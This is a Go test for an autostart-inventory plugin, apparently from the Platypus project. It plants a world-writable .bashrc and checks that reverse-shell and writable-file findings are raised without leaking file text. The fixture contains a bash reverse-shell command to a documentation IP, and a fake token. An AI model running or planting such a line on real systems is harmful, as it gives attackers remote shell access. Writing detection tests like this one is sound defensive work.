//go:build linux

package plugin_test

import (
	"context"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"github.com/WangYihang/Platypus/internal/inventory"
	"github.com/WangYihang/Platypus/internal/storage"
)

// TestSysAutostartLinux_CollectedByServer runs the server's collection
// against the real plugin: this machine, plus a home with a startup file
// that any user may change and that opens a shell.
func TestSysAutostartLinux_CollectedByServer(t *testing.T) {
	reg := installSourceInventoryPlugin(t, "sys-autostart-linux", autostartID, "sys_autostart_linux.wasm")
	home, err := os.MkdirTemp("/home", "platypus-autostart-test-")
	if err != nil {
		t.Skipf("cannot create a home in /home: %v", err)
	}
	t.Cleanup(func() { _ = os.RemoveAll(home) })
	rc := filepath.Join(home, ".bashrc")
	if err := os.WriteFile(rc, []byte("export TOKEN=hunter2\nbash -i >& /dev/tcp/192.0.2.1/4444 0>&1\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.Chmod(rc, 0o666); err != nil { // whatever the umask
		t.Fatal(err)
	}

	ctx := context.Background()
	db, host := serverWithHost(t, "agent-autostart")
	audit, err := inventory.CollectAutostart(ctx, serveRegistry(t, reg, "agent-autostart"), db, host)
	if err != nil {
		t.Fatal(err)
	}
	if audit.Incomplete {
		t.Errorf("incomplete: %v", audit.IncompleteReasons)
	}
	entries, _, total, err := db.Autostart().Entries(ctx, storage.AutostartFilter{HostID: host.ID, Query: rc}, storage.PageOpts{})
	if err != nil || total != 1 {
		t.Fatalf("%d entries for %s, %v", total, rc, err)
	}
	if e := entries[0]; e.Kind != storage.AutostartShell || e.Scope != "user" || e.User != filepath.Base(home) || e.Mode != 0o666 || e.Size == 0 || len(e.Commands) != 0 {
		t.Errorf("entry = %+v", e)
	}
	findings, err := db.Autostart().Findings(ctx, host.ID)
	if err != nil {
		t.Fatal(err)
	}
	for check, want := range map[string]string{"autostart.reverse_shell": rc + " line 2", "autostart.writable_by_everyone": rc} {
		if !slices.ContainsFunc(findings, func(f *storage.AuditFinding) bool { return f.CheckID == check && strings.Contains(f.Evidence, want) }) {
			t.Errorf("no %s finding for %s", check, rc)
		}
	}
	for _, f := range findings {
		if strings.Contains(f.Evidence, "hunter2") || strings.Contains(f.Evidence, "/dev/tcp/") {
			t.Errorf("%s: text of a file in the evidence: %s", f.CheckID, f.Evidence)
		}
	}
	t.Logf("%d entries %v, %d warnings, %d findings", audit.EntriesTotal, audit.Kinds, len(audit.Warnings), len(findings))
}
